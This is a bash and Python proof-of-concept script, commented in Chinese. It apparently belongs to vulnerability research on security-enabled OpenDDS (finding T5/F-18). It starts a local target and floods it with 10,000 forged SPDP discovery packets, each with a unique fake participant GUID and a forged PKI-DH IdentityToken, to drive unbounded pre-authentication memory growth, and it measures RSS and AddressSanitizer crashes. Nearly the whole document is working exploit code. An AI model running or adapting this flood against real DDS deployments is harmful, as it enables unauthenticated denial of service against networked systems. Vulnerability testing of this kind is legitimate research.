#!/bin/bash
# T5/F-18: Security 启用参与者的预认证无界记账洪泛(SDP 假参与者+伪造 IdentityToken)
# 每个唯一 GUID+IdentityToken 进入 validate_remote_identity → validated_remotes + participants_ 无界
E=/root/vuln-work/T5/findings/F-18/evidence.txt
mkdir -p /root/vuln-work/T5/findings/F-18/poc
INJ=/root/vuln-work/T5/injectors
export DDS_ROOT=/root/OpenDDS-sec
export LD_LIBRARY_PATH=/root/OpenDDS-sec/lib:/root/OpenDDS-sec/ACE_wrappers/lib:/root/OpenDDS-sec/ACE_wrappers/TAO/tao:/root/OpenDDS-sec/ACE_wrappers/TAO/orbsvcs
export ASAN_OPTIONS='detect_leaks=0:abort_on_error=1'
ulimit -n 65536
pkill -x sec_sitting 2>/dev/null; sleep 1

cd $INJ
setsid ./sec_sitting -DCPSConfigFile sec-unicast.ini -DCPSDebugLevel 2 -DCPSSecurityDebug 6 > /tmp/t5-target.log 2>&1 &
sleep 10
spid=$(pgrep -x sec_sitting | head -1)
[ -z "$spid" ] && { echo "靶未启动" >> $E; tail -3 /tmp/t5-target.log >> $E; exit 1; }
spdp=$(ss -ulpn | awk -v p=$spid '$0 ~ "pid="p && $4 ~ /^0\.0\.0\.0:/ {split($4,a,":"); print a[2]}' | sort -n | head -1)
echo "==== T5/F-18 预认证记账洪泛 $(date '+%F %T') 靶=$spid SPDP=$spdp" > $E
r0=$(awk '/VmRSS/{print $2}' /proc/$spid/status)
echo "基线 RSS=$r0 kB" >> $E
python3 - "$spid" "$spdp" >> $E 2>&1 << 'PYEOF'
import socket, struct, sys, time
pid, spdp = int(sys.argv[1]), int(sys.argv[2])
def rss():
    try: return int(open(f"/proc/{pid}/status").read().split("VmRSS:")[1].split()[0])
    except Exception: return -1
def rtps(pre, body, flags=0x05, kind=0x15):
    total = 4 + len(body)
    return b"RTPS" + bytes([2,5,1,3]) + pre + bytes([kind, flags]) + struct.pack(">H", total) + body
def param(pid_, value):
    b = struct.pack("<HH", pid_, len(value)) + value
    return b + b"\x00" * ((4 - len(b) % 4) % 4)
def cstr_prop(k, v):
    # Property: string name + string value (PL_CDR)
    nb = struct.pack("<I", len(k)+1) + k.encode() + b"\x00"; nb += b"\x00" * ((4 - len(nb) % 4) % 4)
    vb = struct.pack("<I", len(v)+1) + v.encode() + b"\x00"; vb += b"\x00" * ((4 - len(vb) % 4) % 4)
    return nb + vb
def plist_encap(p): return bytes([0x00,0x03,0x00,0x00]) + b"".join(p)
PART_E = bytes([0x00,0x00,0x01,0xc1])
SPDP_W = bytes([0x00,0x01,0x00,0xc2]); SPDP_R = bytes([0x00,0x01,0x00,0xc7])
def identity_token_props(sn):
    # 伪造 IdentityToken: class_id + 属性串(通过预检 class 版本)
    return cstr_prop("dds.cert.auth.class_id", "DDS:Auth:PKI-DH:1.0") + \
           cstr_prop("dds.cert.identity.sn", sn) + \
           cstr_prop("dds.cert.identity.ca.sn", "unknown-ca")
def spdp_secure_auth(pre, sn, lease=0x7FFFFFFF):
    # 载荷 = encap + params(含 PID_IDENTITY_TOKEN=0x1001: PropertySeq)
    tok = identity_token_props(sn)
    tokseq = struct.pack("<I", 1) + tok  # PropertySeq: count=1
    p = [
        param(0x0015, bytes([2,5,0,0])), param(0x0016, bytes([1,3,0,0])),
        param(0x0050, pre + PART_E), param(0x0058, struct.pack("<I", 0x3)),
        param(0x0032, bytes(12)+bytes([127,0,0,1])+struct.pack("<I", 12345)),
        param(0x0002, struct.pack("<iI", lease, 0)),
        param(0x1001, tokseq),  # PID_IDENTITY_TOKEN
        param(0x0001, b""),
    ]
    body = struct.pack("<HH", 0, 16) + SPDP_R + SPDP_W + struct.pack("<II", 0, 1) + plist_encap(p)
    return rtps(pre, body)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("127.0.0.1", 46222))
base = rss(); print(f"基线 {base} kB")
for batch in range(4):
    for i in range(2500):
        idx = batch*2500 + i
        pre = bytes([idx>>24&0xff, idx>>16&0xff, idx>>8&0xff, idx&0xff])*3
        s.sendto(spdp_secure_auth(pre, f"SN{idx:08d}"), ("127.0.0.1", spdp))
    time.sleep(4)
    r = rss()
    authcnt = 0
    try:
        log = open("/tmp/t5-target.log").read()
        authcnt = log.count("participants in authentication")
    except Exception: pass
    print(f"批次{batch+1}(累计{(batch+1)*2500} 唯一GUID+IdentityToken): {r} kB (Δ{r-base} kB ≈ {(r-base)*1024/max((batch+1)*2500,1):.0f} B/条); auth日志行={authcnt}; {'存活' if r>0 else '死亡!'}")
    if r < 0: break
print(f"结束 RSS={rss()} kB")
PYEOF
sleep 2
echo "终态: $(kill -0 $spid && echo 存活 || echo 死亡), ASAN=$(grep -c 'ERROR: AddressSanitizer' /tmp/t5-target.log)" >> $E
grep -m3 'in authentication' /tmp/t5-target.log >> $E 2>/dev/null
kill -9 $spid 2>/dev/null
